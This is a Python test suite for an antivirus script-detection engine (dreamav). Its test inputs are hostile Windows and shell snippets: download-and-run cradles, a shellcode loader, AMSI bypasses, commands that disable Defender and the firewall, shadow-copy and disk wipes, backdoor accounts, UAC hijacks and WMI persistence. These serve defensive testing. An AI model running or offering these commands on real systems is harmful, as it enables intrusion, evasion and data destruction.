"""脚本规则整理回归：去混淆合并、规则误报收敛与检出增强。"""
from __future__ import annotations

import pytest

import dreamav.scan.scripts as scripts


def _signals(content: str, filename: str) -> set[str]:
    result = scripts.analyze(content.encode("utf-8"), filename)
    assert result.applicable, result.reasons
    return set(result.signals)


# ---- 去混淆：字符串片段合并 / BAT 转义归一化 ----

def test_concatenated_powershell_fragments_are_merged() -> None:
    content = (
        "IEX ([Text.Encoding]::UTF8.GetString("
        "(New-Object Net.WebClient).\"Dow\" + \"nloadData\"(\"http://example.invalid/a\")))"
    )
    signals = _signals(content, "concat.ps1")
    assert {"ps_download", "ps_iex"} <= signals


def test_bat_caret_escape_is_visible_to_command_rules() -> None:
    content = (
        "@echo off\r\n"
        "c^e^r^t^u^t^i^l -urlcache -f http://example.invalid/a.exe a.exe\r\n"
    )
    signals = _signals(content, "caret.bat")
    assert "certutil_download" in signals


def test_single_long_base64_blob_is_reported() -> None:
    blob = "A" * 1600
    result = scripts.analyze(
        f"$s = '{blob}'; Write-Output $s".encode("utf-8"), "one.ps1"
    )
    assert result.applicable
    assert "obf_base64_long" in result.signals


# ---- 异常隔离 ----

def test_single_collector_exception_keeps_other_evidence(monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(_ctx):  # type: ignore[no-untyped-def]
        raise RuntimeError("simulated rule failure")

    fb = scripts._load_fallback()
    monkeypatch.setattr(fb, "_collect_destructive", boom)
    monkeypatch.setattr(scripts, "_analyze_bytes_with_rust", lambda *args, **kwargs: None)
    monkeypatch.setattr(scripts, "_analyze_with_rust", lambda *args, **kwargs: None)
    result = scripts.analyze(b"IEX 'calc.exe'", "iex.ps1")
    assert result.applicable
    assert "ps_iex" in result.signals


# ---- PowerShell 误报收敛与检出补齐 ----

def test_securestring_marshal_conversion_is_not_shellcode() -> None:
    content = (
        "Add-Type -AssemblyName System.Security\n"
        "$b = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($secret)\n"
        "$plain = [Runtime.InteropServices.Marshal]::PtrToStringBSTR($b)\n"
    )
    assert "ps_marshal_shellcode" not in _signals(content, "credential.ps1")


def test_marshal_memory_and_thread_loader_is_shellcode() -> None:
    content = """
Add-Type @"
using System.Runtime.InteropServices;
public static class Native {
  [DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
  [DllImport("kernel32")] public static extern IntPtr CreateThread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);
}
"@
$p = [Native]::VirtualAlloc([IntPtr]::Zero, 100, 0x3000, 0x40)
[Runtime.InteropServices.Marshal]::Copy($buf, 0, $p, $buf.Length)
[Native]::CreateThread([IntPtr]::Zero, 0, $p, [IntPtr]::Zero, 0, [IntPtr]::Zero)
"""
    assert "ps_marshal_shellcode" in _signals(content, "loader.ps1")


def test_amsi_api_reference_without_tampering_is_not_bypass() -> None:
    content = (
        "$ctx = [AmsiContext]::new()\n"
        "Write-Output $ctx.AmsiSession\n"
    )
    assert "ps_amsi_bypass" not in _signals(content, "amsi-info.ps1")


def test_amsi_context_tampering_is_bypass() -> None:
    content = (
        '$f = $t.GetField("amsiContext", "NonPublic,Static")\n'
        "$f.SetValue($null, [IntPtr]::Zero)\n"
    )
    assert "ps_amsi_bypass" in _signals(content, "bypass.ps1")


def test_reflection_amsi_bypass_without_literal_amsi() -> None:
    content = (
        "[Ref].Assembly.GetTypes() | ForEach-Object {\n"
        '  if ($_.Name -like "*iUtils") { $_.GetFields("NonPublic,Static") }\n'
        "}\n"
    )
    assert "ps_amsi_bypass" in _signals(content, "reflect.ps1")


def test_mppreference_without_disable_or_exclusion_is_not_flagged() -> None:
    content = "Set-MpPreference -ScanScheduleQuickScanTime 120\n# do not disable anything\n"
    assert "ps_defender_exclusion" not in _signals(content, "scan-plan.ps1")


def test_mppreference_disable_realtime_is_flagged() -> None:
    content = "Set-MpPreference -DisableRealtimeMonitoring $true\n"
    assert "ps_defender_exclusion" in _signals(content, "mpset.ps1")


# ---- 计划任务：保留恶意检出、避免正常管理员脚本误报 ----

def test_benign_scheduled_task_is_not_payload() -> None:
    content = (
        'schtasks /create /tn Backup /tr "powershell.exe -File C:\\\\Scripts\\\\backup.ps1" '
        "/ru SYSTEM /sc daily\n"
    )
    signals = _signals(content, "backup.bat")
    assert "schtasks_create" in signals
    assert "schtasks_system" in signals
    assert "schtasks_payload" not in signals


def test_scheduled_task_with_hidden_encoded_payload_is_flagged() -> None:
    content = (
        'schtasks /create /tn Upd /tr "powershell.exe -w hidden -enc SQBFAFgA" '
        "/ru SYSTEM /sc minute\n"
    )
    signals = _signals(content, "upd.bat")
    assert {"schtasks_create", "schtasks_system", "schtasks_payload"} <= signals


def test_register_scheduled_task_hidden_payload_is_flagged() -> None:
    content = (
        '$a = New-ScheduledTaskAction -Execute "powershell.exe" '
        '-Argument "-w hidden -enc SQBFAFgA"\n'
        "Register-ScheduledTask -TaskName Upd -Action $a -User SYSTEM\n"
    )
    signals = _signals(content, "regtask.ps1")
    assert {"schtasks_create", "schtasks_system", "schtasks_payload"} <= signals


def test_benign_scheduled_task_with_temp_log_argument_is_not_payload() -> None:
    content = (
        'schtasks /create /tn Backup /tr "powershell.exe -File C:\\\\Scripts\\\\backup.ps1 '
        '-Log %TEMP%\\\\backup.log" /ru SYSTEM /sc daily\n'
    )
    assert "schtasks_payload" not in _signals(content, "backup-log.bat")


def test_scheduled_task_running_user_temp_exe_is_payload() -> None:
    content = 'schtasks /create /tn Upd /tr "%TEMP%\\\\upd.exe" /ru SYSTEM /sc daily\n'
    assert "schtasks_payload" in _signals(content, "temp-exe.bat")


def test_marshal_alloc_and_copy_without_execution_is_not_shellcode() -> None:
    content = (
        "$p = [Runtime.InteropServices.Marshal]::AllocHGlobal(1024)\n"
        "[Runtime.InteropServices.Marshal]::Copy($buf, 0, $p, $buf.Length)\n"
        "[Runtime.InteropServices.Marshal]::FreeHGlobal($p)\n"
    )
    assert "ps_marshal_shellcode" not in _signals(content, "buffer.ps1")


# ---- 服务看门狗误报收敛 ----

def test_plain_service_restart_is_not_watchdog() -> None:
    content = "@echo off\r\nnet stop MyService\r\nnet start MyService\r\n"
    assert "watchdog_service_restart" not in _signals(content, "restart.bat")


def test_loop_poll_and_restart_form_watchdog() -> None:
    content = (
        "@echo off\r\n"
        ":loop\r\n"
        'tasklist | findstr /i "agent.exe" >nul\r\n'
        "if errorlevel 1 (\r\n"
        "  ping -n 5 127.0.0.1 >nul\r\n"
        "  net start AgentSvc\r\n"
        ")\r\n"
        "goto loop\r\n"
    )
    signals = _signals(content, "watchdog.bat")
    assert {"watchdog_loop", "watchdog_process_poll", "watchdog_service_restart"} <= signals


# ---- 破坏性操作误报收敛 ----

def test_temp_and_own_program_cleanup_is_not_mass_delete() -> None:
    content = (
        "@echo off\r\n"
        'rd /s /q "%TEMP%\\build"\r\n'
        'rmdir /s /q "C:\\Program Files\\MyApp"\r\n'
        'rd /s /q C:\\Windows\\Temp\r\n'
    )
    signals = _signals(content, "cleanup.bat")
    assert "destroy_mass_delete" not in signals
    assert "destroy_system_folder" not in signals


def test_single_file_remove_under_system32_is_not_system_folder() -> None:
    content = "Remove-Item -Force C:\\Windows\\System32\\old.dll\n"
    assert "destroy_system_folder" not in _signals(content, "fix.ps1")


def test_recursive_wipe_of_users_root_is_flagged() -> None:
    content = "@echo off\r\nrd /s /q C:\\Users\\*\r\n"
    signals = _signals(content, "wipe.bat")
    assert "destroy_mass_delete" in signals


def test_recursive_remove_of_system32_is_flagged() -> None:
    content = "Remove-Item -Recurse -Force C:\\Windows\\System32\n"
    assert "destroy_system_folder" in _signals(content, "wipesys.ps1")


def test_bcdedit_description_change_is_not_boot_sabotage() -> None:
    content = 'bcdedit /set {current} description "Windows 11"\n'
    assert "destroy_boot_config" not in _signals(content, "boot.ps1")


def test_bcdedit_recovery_disable_is_boot_sabotage() -> None:
    content = "bcdedit /set {default} recoveryenabled no\n"
    assert "destroy_boot_config" in _signals(content, "recovery.bat")


def test_diskpart_clean_requires_select_disk_context() -> None:
    benign = "echo use diskpart to clean up temp files\r\ndel /q %temp%\\*.tmp\r\n"
    assert "destroy_disk_format" not in _signals(benign, "notes.bat")
    bad = "echo select disk 0\r\necho clean\r\n) | diskpart\r\n"
    assert "destroy_disk_format" in _signals(bad, "disk.bat")


# ---- 防御规避误报收敛 / 检出补齐 ----

def test_timeout_360_or_average_is_not_av_disable() -> None:
    content = (
        "@echo off\r\n"
        "net stop MyService\r\n"
        "timeout /t 360\r\n"
        "echo average 30 seconds\r\n"
    )
    assert "defense_av_disable" not in _signals(content, "app.bat")


def test_stop_av_service_and_powershell_variants_are_flagged() -> None:
    assert "defense_av_disable" in _signals("net stop WinDefend\n", "stop.bat")
    assert "defense_av_disable" in _signals("Stop-Service -Name WinDefend\n", "stop.ps1")
    assert "defense_av_disable" in _signals(
        "Set-Service -Name WinDefend -StartupType Disabled\n", "disable.ps1"
    )
    assert "defense_av_disable" in _signals(
        "sc config WinDefend start= disabled\n", "disable.bat"
    )
    assert "defense_av_disable" in _signals(
        "Stop-Process -Name MsMpEng -Force\n", "kill.ps1"
    )


def test_netsh_state_on_with_unrelated_disable_comment_is_not_flagged() -> None:
    content = "netsh advfirewall set allprofiles state on\r\nrem disable logging\r\n"
    assert "defense_firewall_disable" not in _signals(content, "fw.bat")


def test_netsh_state_off_is_flagged() -> None:
    content = "netsh advfirewall set allprofiles state off\r\n"
    assert "defense_firewall_disable" in _signals(content, "fw-off.bat")


# ---- VBS / Shell 规则 ----

def test_vbs_log_write_without_self_reference_is_not_worm() -> None:
    content = (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        'Set f = fso.OpenTextFile("C:\\logs\\app.log", 2, True)\r\n'
        'f.WriteLine "start"\r\n'
        "f.Close\r\n"
    )
    assert "worm_file_infection" not in _signals(content, "logger.vbs")


def test_vbs_self_copy_infection_is_still_flagged() -> None:
    content = (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        "Set f = fso.OpenTextFile(WScript.ScriptFullName, 2)\r\n"
        'Set g = fso.OpenTextFile("victim.vbs", 2, True)\r\n'
        "g.Write f.ReadAll\r\n"
    )
    assert "worm_file_infection" in _signals(content, "worm.vbs")


def test_vbs_wmi_getobject_is_not_shell_run() -> None:
    content = (
        'Set w = GetObject("winmgmts:")\r\n'
        'Set p = w.Get("Win32_Process")\r\n'
        'p.Exec("cmd /c echo hi")\r\n'
    )
    assert "vbs_shell_run" not in _signals(content, "wmi.vbs")


def test_curl_download_to_tmp_without_execution_is_not_shell_dropper() -> None:
    content = "#!/bin/sh\ncurl https://example.com/docs -o /tmp/notes.txt\necho done\n"
    assert "shell_remote_pipe" not in _signals(content, "download.sh")


def test_shell_pipe_and_interpreter_execution_are_still_flagged() -> None:
    piped = "#!/bin/sh\ncurl -s https://example.com/x.sh | bash\n"
    assert "shell_remote_pipe" in _signals(piped, "pipe.sh")
    interp = "#!/bin/sh\nwget https://example.com/x.sh -O /tmp/x.sh\npython3 /tmp/x.sh\n"
    assert "shell_remote_pipe" in _signals(interp, "interp.sh")


# ---- 其他规则修正 ----

def test_hkcr_file_association_hijack_is_flagged() -> None:
    content = "reg add HKCR\\txtfile\\shell\\open\\command /ve /d evil.exe /f\n"
    assert "file_association_hijack" in _signals(content, "assoc.bat")


def test_uac_fodhelper_requires_matching_hijack_path_nearby() -> None:
    bad = (
        "reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command "
        "/ve /d payload.exe /f\r\nstart fodhelper.exe\r\n"
    )
    assert "uac_bypass_fodhelper" in _signals(bad, "uac.bat")
    benign = "eventvwr\r\ncmd /c echo hello\r\nreg add HKCU\\Software\\Classes\\foo /f\r\n"
    assert "uac_bypass_fodhelper" not in _signals(benign, "event.bat")


def test_decoded_payload_keeps_vbs_kind_instead_of_forced_ps1() -> None:
    import base64

    payload = (
        'Set s = CreateObject("WScript.Shell")\r\n'
        's.Run "powershell -w hidden -enc AAAA", 0\r\n'
    )
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    script = (
        "$b = [Convert]::FromBase64String('" + blob + "')\r\n"
        "[Text.Encoding]::Unicode.GetString($b) | IEX\r\n"
    )
    signals = _signals(script, "wrapper.ps1")
    assert "ps_iex" in signals
    assert "obf_base64_script" in signals
    assert "vbs_shell_run" in signals


# ---- AMSI 高置信规则表一致性 / 真实脚本链回退 ----

def test_amsi_high_confidence_ids_exist_in_rule_registry() -> None:
    from dreamav import amsi

    known = set(scripts.SIGNAL_WEIGHTS)
    assert set(amsi.AMSI_CRITICAL_SIGNALS) <= known
    for combo in amsi.AMSI_SIGNAL_COMBOS:
        assert set(combo) <= known


def test_amsi_engine_scanner_fallback_uses_refined_rules() -> None:
    from dreamav import amsi

    class Result:
        verdict = type("V", (), {"value": "suspicious"})()
        score = 0.1
        reasons: list[str] = []
        yara_hits: list[dict] = []
        script = None

    class Engine:
        def scan_bytes(self, _data, label, detached):
            return Result()

    scanner = amsi.engine_scanner(lambda: Engine())
    loader = (
        b'Add-Type @"\n'
        b'[DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);\n'
        b'[DllImport("kernel32")] public static extern IntPtr CreateThread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);\n'
        b'"@\n'
        b'$p = VirtualAlloc(0, 100, 0x3000, 0x40)\n'
        b'[Runtime.InteropServices.Marshal]::Copy($buf, 0, $p, $buf.Length)\n'
        b'CreateThread(0, 0, $p, 0, 0, 0)\n'
    )
    status = scanner(loader, "loader.ps1")[0]
    assert status == amsi.STATUS_DETECTED
    benign = (
        b"$b = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($secret)\n"
        b"[Runtime.InteropServices.Marshal]::PtrToStringBSTR($b)\n"
    )
    assert scanner(benign, "credential.ps1")[0] == amsi.STATUS_NOT_DETECTED


# ---- 第二轮：Rust 规则引擎、拆分载荷与误报收敛 ----

def _rust_script_ready() -> bool:
    from dreamav import rust_core

    if not rust_core.available():
        return False
    return "script.scan" in ((rust_core.info().get("script") or {}).get("ops") or [])


def test_rust_script_engine_is_active_and_matches_python_fallback() -> None:
    from dreamav import rust_core

    if not _rust_script_ready():
        pytest.skip("Rust dreamav-core script.scan 尚未构建")
    raw = rust_core.script_scan("IEX 'calc.exe'", "ps1")
    assert "ps_iex" in [item["id"] for item in raw["signals"]]

    samples = [
        (
            'IEX ([Text.Encoding]::UTF8.GetString((New-Object Net.WebClient).'
            '"Dow" + "nloadData"("http://example.invalid/a")))',
            "concat.ps1",
        ),
        ("@echo off\r\nc^e^r^t^u^t^i^l -urlcache -f http://x/a.exe a.exe\r\n", "caret.bat"),
        ("Set-MpPreference -DisableRealtimeMonitoring $false\n", "enable.ps1"),
        ("Set-MpPreference -DisableRealtimeMonitoring $true\n", "disable.ps1"),
        ("[Ref].Assembly.GetTypes() | % { $_.GetFields('NonPublic') }\n", "reflect.ps1"),
        ("rd /s /q C:\\Windows\\Temp\r\n", "cleanup.bat"),
        ("rd /s /q C:\\Users\\*\r\n", "wipe.bat"),
        ("netsh advfirewall set allprofiles state on\r\nrem disable x\r\n", "fw.bat"),
        ("#!/bin/sh\ncurl -s https://example.invalid/x.sh | python3\n", "pipe.sh"),
        ('Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
         'Set f = fso.OpenTextFile("C:\\logs\\app.log", 2, True)\r\n', "log.vbs"),
    ]
    for text, name in samples:
        rust_result = scripts.analyze(text.encode("utf-8"), name)
        py_result = scripts._analyze_python_text(text, rust_result.kind)
        assert rust_result.signals == py_result.signals, (name, rust_result.signals, py_result.signals)
        assert rust_result.score == py_result.score, name


def test_rust_direct_script_scan_abi_matches_json_path() -> None:
    from dreamav import rust_core

    if not _rust_script_ready():
        pytest.skip("Rust dreamav-core script.scan 尚未构建")
    script_info = rust_core.info(refresh=True).get("script") or {}
    assert "dreamav_script_scan" in (script_info.get("c_abi") or [])
    sample = "Write-Host '中文'\x00\npowershell.exe -NoProfile -EncodedCommand SQBFAFgA\r\n"
    direct = rust_core.script_scan(sample, "ps1")
    wrapped = rust_core.call("script.scan", text=sample, kind="ps1")
    assert direct == wrapped
    assert "ps_hidden" in [item["id"] for item in direct["signals"]]


def test_rust_byte_analyze_matches_legacy_across_encodings_and_gates(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from dreamav import rust_core

    if not _rust_script_ready():
        pytest.skip("Rust dreamav-core script.scan 尚未构建")
    script_info = rust_core.info(refresh=True).get("script") or {}
    assert "dreamav_script_analyze" in (script_info.get("c_abi") or [])

    pe = b"MZ" + b"\x00" * 0x3A + (0x40).to_bytes(4, "little") + b"PE\x00\x00" + b"\x00" * 0x40
    markup = (
        b"@media x { font-family: a; border-radius: 1; background-color: b; }\n" * 4
    )
    samples = [
        ("powershell.exe -NoProfile -EncodedCommand SQBFAFgA\r\n".encode("utf-8"), "a.ps1"),
        ("Write-Host 'ok'\r\n".encode("utf-16-le"), "u16.ps1"),
        (b"\xff\xfe" + "powershell.exe -NoProfile -EncodedCommand SQBFAFgA\r\n".encode("utf-16-le"), "bom16.ps1"),
        (b"\xef\xbb\xbf" + "sc.exe create Ev binPath= \"C:\\temp\\ev.exe\"\r\n".encode("utf-8"), "bom8.bat"),
        ("@echo off\r\nsc create Ev binPath= \"C:\\temp\\ev.exe\"\r\n".encode("utf-8"), "a.bat"),
        (b"PK\x03\x04stub", "zip.ps1"),
        (pe, "pe.bat"),
        (b"print('hello')\n", "note.txt"),
        (markup, "style.js"),
        ("echo 测试\r\n".encode("cp936"), "cn.bat"),
    ]
    assert rust_core.script_analyze(samples[0][0], ".ps1")["handled"] is True
    assert rust_core.script_analyze(samples[1][0], ".ps1")["encoding"] == "utf-16-le"
    assert rust_core.script_analyze(samples[-1][0], ".bat")["handled"] is False

    direct_results = [scripts.analyze(data, name) for data, name in samples]
    monkeypatch.setattr(rust_core, "script_analyze", lambda *args, **kwargs: None)
    legacy_results = [scripts.analyze(data, name) for data, name in samples]
    for (data, name), direct, legacy in zip(samples, direct_results, legacy_results):
        assert (
            direct.applicable, direct.kind, direct.signals, direct.reasons, direct.score
        ) == (
            legacy.applicable, legacy.kind, legacy.signals, legacy.reasons, legacy.score
        ), (name, data[:32])


def test_rust_script_fallback_is_lazy_loaded_only_when_needed() -> None:
    import subprocess
    import sys
    from pathlib import Path

    code = (
        "import sys\n"
        "import dreamav.scan.scripts as s\n"
        "assert 'dreamav.scan.scripts_fallback' not in sys.modules\n"
        "assert not any(hasattr(v, 'pattern') for v in vars(s).values())\n"
        "r = s.analyze(b\"IEX 'calc.exe'\", 'x.ps1')\n"
        "assert r.applicable and 'ps_iex' in r.signals\n"
        "assert 'dreamav.scan.scripts_fallback' not in sys.modules\n"
        "py = s._analyze_python_text(\"IEX 'calc.exe'\", 'ps1')\n"
        "assert py.signals == r.signals\n"
        "assert 'dreamav.scan.scripts_fallback' in sys.modules\n"
    )
    subprocess.run(
        [sys.executable, "-c", code],
        cwd=str(Path(__file__).resolve().parents[1]),
        check=True,
        capture_output=True,
        text=True,
        timeout=60,
    )


def test_analyze_prefers_rust_backend_when_available(monkeypatch: pytest.MonkeyPatch) -> None:
    if not _rust_script_ready():
        pytest.skip("Rust dreamav-core script.scan 尚未构建")

    def fail_python(*_args, **_kwargs):
        raise AssertionError("Rust 引擎可用时不应回退 Python 规则")

    monkeypatch.setattr(scripts, "_analyze_python_text", fail_python)
    result = scripts.analyze(b"IEX 'calc.exe'", "iex.ps1")
    assert result.applicable and "ps_iex" in result.signals


def test_mppreference_disable_false_and_zero_do_not_flag() -> None:
    for value in ("$false", "0", "'$false'"):
        content = f"Set-MpPreference -DisableRealtimeMonitoring {value}\n"
        assert "ps_defender_exclusion" not in _signals(content, "enable.ps1")
    assert "ps_defender_exclusion" in _signals(
        "Set-MpPreference -DisableRealtimeMonitoring $true\n", "disable.ps1"
    )


def test_split_frombase64_argument_is_merged_and_decoded() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-8")).decode("ascii")
    script = f'[Convert]::FromBase64String("{blob[:40]}" + "{blob[40:]}")\n'
    signals = _signals(script, "split-b64.ps1")
    assert {"ps_frombase64", "ps_iex", "ps_download"} <= signals


def test_quoted_and_split_encoded_command_is_decoded() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    # PowerShell -EncodedCommand 使用 UTF-16LE Base64；拆分后再拼接。
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    script = (
        'powershell.exe -NoProfile -EncodedCommand '
        f'"{blob[:40]}" + "{blob[40:]}"\n'
    )
    signals = _signals(script, "encoded-split.ps1")
    assert "ps_encoded_command" in signals
    assert {"ps_iex", "ps_download"} <= signals


def test_scheduled_task_short_hidden_switch_is_payload() -> None:
    content = (
        'schtasks /create /tn Upd /tr "powershell.exe -w h -enc SQBFAFgA" '
        "/ru SYSTEM /sc minute\n"
    )
    assert "schtasks_payload" in _signals(content, "upd.bat")


def test_execute_user_temp_script_target_is_flagged() -> None:
    content = 'Start-Process "$env:TEMP\\payload.ps1"\n'
    assert "execute_user_temp" in _signals(content, "run.ps1")


def test_persist_run_key_variable_defined_before_key_is_suspicious() -> None:
    content = (
        '$p = "$env:TEMP\\start.vbs"\n'
        'New-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
        "-Name Upd -Value $p\n"
    )
    signals = _signals(content, "run.ps1")
    assert {"persist_run_key", "persist_run_key_suspicious"} <= signals


def test_set_service_disabled_before_name_is_flagged() -> None:
    content = "Set-Service -StartupType Disabled -Name WinDefend\n"
    assert "defense_av_disable" in _signals(content, "disable.ps1")


def test_shell_pipe_to_python_is_flagged() -> None:
    content = "#!/bin/sh\ncurl -s https://example.invalid/x | python3\n"
    assert "shell_remote_pipe" in _signals(content, "pipe.sh")


def test_vbs_script_generator_is_not_file_infection() -> None:
    content = (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        'Set f = fso.OpenTextFile("generated.vbs", 2, True)\r\n'
        'f.WriteLine "MsgBox 1"\r\n'
        "f.Close\r\n"
    )
    assert "worm_file_infection" not in _signals(content, "generator.vbs")


def test_bat_single_redirect_script_dropper_is_flagged() -> None:
    content = (
        "@echo off\r\n"
        r"echo sc create Evsvc binpath= C:\Windows\Temp\ev.exe > a.bat" "\r\n"
        r"echo reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Upd > b.bat" "\r\n"
    )
    assert "script_writes_script" in _signals(content, "drop.bat")


# ---- 第三轮：PowerShell 参数简写、工具 .exe 后缀、凭据转储与新防御规则 ----

def test_encoded_command_full_prefix_abbreviations_and_multiple_payloads() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    for switch in ("-ec", "-en", "-enc", "-enco", "-encoded", "-encodedcom"):
        signals = _signals(f"powershell.exe -NoProfile {switch} {blob}\n", "enc.ps1")
        assert "ps_encoded_command" in signals, switch
        assert {"ps_iex", "ps_download"} <= signals, switch

    benign = base64.b64encode("Write-Output ok".encode("utf-16-le")).decode("ascii")
    content = (
        f"powershell -enc {benign}\n"
        f"powershell -encoded {blob}\n"
    )
    signals = _signals(content, "multi.ps1")
    assert "ps_encoded_command" in signals
    assert {"ps_iex", "ps_download"} <= signals


def test_encoded_command_split_into_many_fragments_is_merged() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    parts = [blob[index:index + 20] for index in range(0, len(blob), 20)]
    expression = " + ".join(f'"{part}"' for part in parts)
    signals = _signals(f"powershell -EncodedCommand {expression}\n", "fragments.ps1")
    assert "ps_encoded_command" in signals
    assert {"ps_iex", "ps_download"} <= signals


def test_iwr_and_irm_alias_download_are_detected() -> None:
    for content in (
        "iwr http://example.invalid/a.ps1 | iex\n",
        "irm https://example.invalid/a | iex\n",
    ):
        assert {"ps_download", "ps_iex"} <= _signals(content, "alias.ps1")
    assert "ps_download" not in _signals('Write-Output "iwr"\n', "no-download.ps1")


def test_amsi_initialize_with_patch_action_is_bypass() -> None:
    content = (
        '$h = [Runtime.InteropServices.Marshal]::LoadLibrary("amsi.dll")\n'
        "[Runtime.InteropServices.Marshal]::GetProcAddress($h, 'AmsiInitialize')\n"
    )
    assert "ps_amsi_bypass" in _signals(content, "amsi-init.ps1")
    assert "ps_amsi_bypass" not in _signals('Write-Output "amsi.dll"\n', "amsi-name.ps1")


def test_mppreference_expanded_disable_switches() -> None:
    for switch in (
        "-DisableArchiveScanning",
        "-DisableEmailScanning",
        "-DisableRemovableDriveScanning",
        "-DisableScanningNetworkFiles",
    ):
        assert "ps_defender_exclusion" in _signals(
            f"Set-MpPreference {switch} $true\n", "mp.ps1"
        ), switch
        assert "ps_defender_exclusion" not in _signals(
            f"Set-MpPreference {switch} $false\n", "mp-ok.ps1"
        ), switch


def test_exe_suffixed_shadow_log_and_disk_tools_are_detected() -> None:
    content = (
        "@echo off\r\n"
        "vssadmin.exe delete shadows /all /quiet\r\n"
        "wmic.exe shadowcopy delete\r\n"
        "wevtutil.exe cl Security\r\n"
        "cipher.exe /w C:\\\r\n"
        "wbadmin.exe delete catalog -quiet\r\n"
    )
    signals = _signals(content, "tools.bat")
    assert {"destroy_shadow_copies", "defense_wevtutil_clear", "destroy_disk_format"} <= signals


def test_exe_suffixed_account_commands_and_add_localgroup_member() -> None:
    content = (
        "@echo off\r\n"
        "net.exe user backdoor P@ssw0rd /add\r\n"
        "net1.exe localgroup administrators backdoor /add\r\n"
    )
    signals = _signals(content, "account.bat")
    assert {"account_add", "account_password_set", "account_privilege_add"} <= signals
    assert "account_privilege_add" in _signals(
        'Add-LocalGroupMember -Group "Administrators" -Member "backdoor"\n', "add.ps1"
    )
    assert "account_privilege_add" in _signals(
        'Add-LocalGroupMember -SID S-1-5-32-544 -Member "backdoor"\n', "add-sid.ps1"
    )


def test_sc_exe_service_and_powershell_temp_binarypath() -> None:
    assert "persist_service_create" in _signals(
        'sc.exe create Evsvc binPath= "%TEMP%\\ev.exe"\n', "svc.bat"
    )
    assert "persist_service_create" in _signals(
        'New-Service -Name Ev -BinaryPathName "$env:TEMP\\ev.exe"\n', "svc.ps1"
    )
    assert "persist_service_create" not in _signals(
        'New-Service -Name Demo -BinaryPathName "C:\\Program Files\\App\\svc.exe"\n',
        "svc-ok.ps1",
    )


def test_scheduled_task_nt_authority_and_ps_env_temp_payload() -> None:
    content = (
        'schtasks /create /tn Upd /tr "powershell -w hidden -enc SQBFAFgA" '
        '/ru "NT AUTHORITY\\SYSTEM" /sc onstart\r\n'
    )
    assert {"schtasks_create", "schtasks_payload", "schtasks_system"} <= _signals(
        content, "task.bat"
    )
    assert "schtasks_payload" in _signals(
        'schtasks /create /tn Upd /tr "powershell $env:TEMP\\x.ps1" /sc onlogon\r\n',
        "task-env.bat",
    )
    assert {"schtasks_create", "schtasks_system"} <= _signals(
        'Register-ScheduledTask -TaskName Upd -Action $a -User "NT AUTHORITY\\SYSTEM"\n',
        "task.ps1",
    )


def test_full_hive_file_association_hijack_and_new_progids() -> None:
    content = (
        'Set-ItemProperty -Path "Registry::HKEY_CLASSES_ROOT\\txtfile\\shell\\open\\command" '
        '-Value "wscript.exe C:\\a.vbs"\n'
    )
    assert "file_association_hijack" in _signals(content, "assoc.ps1")
    assert "file_association_hijack" in _signals(
        'reg add "HKCR\\vbsfile\\shell\\open\\command" /ve /d "powershell -enc AAA" /f\r\n',
        "assoc.bat",
    )
    assert "file_association_hijack" not in _signals(
        'Get-ItemProperty "Registry::HKEY_CLASSES_ROOT\\txtfile\\shell\\open\\command"\n',
        "query.ps1",
    )


def test_wmi_active_script_consumer_and_binding_are_persistence() -> None:
    positives = (
        'Set c = GetObject("winmgmts:root\\subscription:ActiveScriptEventConsumer").SpawnInstance_\nc.Put_\n',
        'Set b = GetObject("winmgmts:root\\subscription:__FilterToConsumerBinding").SpawnInstance_\nb.Put_\n',
        'Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments @{Name="x"}\n',
        'wmic /namespace:\\\\root\\subscription path __EventFilter create Name="x"\n',
        'Register-WmiEvent -Query "SELECT * FROM __InstanceCreationEvent" -Action $a\n',
        'mofcomp evil.mof\ninstance of __EventFilter { Name = "x"; }\n',
    )
    for content in positives:
        assert "persist_wmi_event" in _signals(content, "wmi.vbs"), content
    for content in (
        'Set c = GetObject("winmgmts:").Get("ActiveScriptEventConsumer")\n',
        "Get-WmiObject -Class __EventFilter -Namespace root/subscription\n",
        "Get-CimInstance -ClassName CommandLineEventConsumer\n",
        'Get-WmiObject -Class __EventFilter\noutput_file = "report.txt"\n',
    ):
        assert "persist_wmi_event" not in _signals(content, "wmi-read.vbs"), content


def test_single_core_process_kill_flagged_but_single_svchost_not() -> None:
    assert "defense_process_kill_critical" in _signals(
        "@echo off\r\ntaskkill /f /im lsass.exe\r\n", "kill-core.bat"
    )
    assert "defense_process_kill_critical" in _signals(
        "Stop-Process -Name lsass -Force\n", "kill-core.ps1"
    )
    assert "defense_process_kill_critical" not in _signals(
        "Stop-Process -Name svchost -Force\n", "kill-svchost.ps1"
    )
    assert "defense_process_kill_critical" not in _signals(
        "@echo off\r\ntaskkill /f /im svchost.exe\r\n", "kill-svchost.bat"
    )
    assert "defense_process_kill_critical" in _signals(
        "@echo off\r\ntaskkill /f /im svchost.exe\r\ntaskkill /f /im services.exe\r\n",
        "kill-batch.bat",
    )


